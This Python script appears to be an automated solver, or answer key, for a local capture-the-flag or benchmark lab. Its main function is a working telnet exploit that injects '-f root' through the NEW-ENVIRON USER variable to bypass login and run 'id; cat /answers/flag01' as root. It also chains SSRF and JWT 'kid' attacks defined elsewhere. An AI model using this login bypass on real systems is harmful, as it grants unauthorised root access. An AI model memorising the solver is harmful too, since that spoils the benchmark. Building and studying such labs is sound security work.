import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import io
import json
import re
import select
import socket
import struct
import time
import urllib.parse
import uuid
import zipfile


def solve_telnet():
    s = socket.create_connection(("127.0.0.1", 2323), timeout=5)
    s.setblocking(False)
    t0 = time.time()
    out = b""
    sent = 0.0
    while time.time() - t0 < 6:
        r, _, _ = select.select([s], [], [], 0.1)
        if r:
            d = s.recv(4096)
            if not d:
                break
            out += d
            i = 0
            while i < len(d):
                if i + 2 < len(d) and d[i] == 255:
                    c, o = d[i + 1], d[i + 2]
                    if c == 253:
                        if o in (24, 32, 39):
                            s.sendall(bytes([255, 251, o]))
                        else:
                            s.sendall(bytes([255, 252, o]))
                        i += 3
                        continue
                    if c == 251:
                        s.sendall(bytes([255, 253, o]))
                        i += 3
                        continue
                    if c == 250:
                        j = d.find(bytes([255, 240]), i + 2)
                        if j < 0:
                            break
                        sub = d[i + 2:j]
                        if len(sub) > 1 and sub[1] == 1:
                            if sub[0] == 39:
                                s.sendall(bytes([255, 250, 39, 0, 0]) + b"USER" +
                                          bytes([1]) + b"-f root" + bytes([255, 240]))
                            elif sub[0] == 24:
                                s.sendall(bytes([255, 250, 24, 0]) + b"xterm" +
                                          bytes([255, 240]))
                            elif sub[0] == 32:
                                s.sendall(bytes([255, 250, 32, 0]) + b"38400,38400" +
                                          bytes([255, 240]))
                        i = j + 2
                        continue
                i += 1
        if sent == 0.0 and time.time() - t0 > 1.5:
            s.sendall(b"id; cat /answers/flag01; echo __END__\n")
            sent = time.time()
        if sent and time.time() - sent > 1.0:
            if b"__END__" in out:
                break
            s.sendall(b"cat /answers/flag01; echo __END__\n")
            sent = time.time()
    s.close()
    return find_flag(out.decode("utf-8", "replace"))


def solve(meta):
    by = {m["id"]: m for m in meta}
    order = ["flag02", "flag03", "flag04", "flag05", "flag06",
             "flag07", "flag09", "flag08"]
    for fid in order:
        m = by[fid]
        if fid == "flag03":
            C.solve_portal_ssrf()
        else:
            solve_standard(1, m["svc"], fid, m["kind"], m["path"],
                           service_call(1, m["svc"]))
        if fid == "flag09" and not C.TOKENS.get(2):
            C.reveal_for(1, "l1-jump", "flag09", "jwt_kid", "/api/admin")
    f = solve_telnet()
    if f:
        C.RESULTS["flag01"] = f
